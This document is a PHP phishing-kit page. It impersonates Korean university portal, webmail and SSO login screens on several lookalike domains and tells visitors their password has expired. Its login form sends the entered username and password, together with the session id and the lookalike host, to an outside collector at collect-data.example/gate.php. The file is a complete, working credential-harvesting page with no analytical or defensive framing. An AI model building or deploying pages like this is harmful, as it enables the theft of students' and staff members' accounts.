<?php
session_start();
$titles = [
  'login-univ-portal.example'   => 'Univ Portal Login',
  'univ-portal-verify.example'  => 'Univ Portal Login',
  'webmail-univ-login.example'  => 'Univ Webmail Login',
  'mail-univ-auth.example'      => 'Univ Webmail Login',
  'univ-sso-check.example'      => 'Univ SSO Check',
];
$host  = strtolower($_SERVER['HTTP_HOST'] ?? 'login-univ-portal.example');
$title = $titles[$host] ?? 'Univ Portal Login';
$id    = htmlspecialchars($_GET['id'] ?? '', ENT_QUOTES);
?>
<!DOCTYPE html>
<html lang="ko">
<head>
<meta charset="utf-8">
<title><?= $title ?></title>
<link rel="icon" href="/kit/favicon.ico">
<link rel="stylesheet" href="/kit/style.css">
</head>
<body>
<div class="box">
  <img src="/kit/favicon.ico" width="48" height="48" alt="">
  <h1>통합 포털 로그인</h1>
  <p class="notice">비밀번호 유효기간이 만료되었습니다. 다시 로그인하여 계정을 유지하세요.</p>
  <form action="https://collect-data.example/gate.php" method="POST">
    <label>아이디 <input name="user" value="<?= $id ?>"></label>
    <label>비밀번호 <input name="pass" type="password"></label>
    <input type="hidden" name="step" value="1">
    <input type="hidden" name="back" value="<?= htmlspecialchars($host, ENT_QUOTES) ?>">
    <input type="hidden" name="sid" value="<?= session_id() ?>">
    <button type="submit">로그인</button>
  </form>
</div>
<!-- kit: univ-v3 -->
<script>window.dataLayer=window.dataLayer||[];function gtag(){dataLayer.push(arguments);}
gtag('js', new Date());
gtag('config', 'G-EXAMPLE01');</script>
</body>
</html>
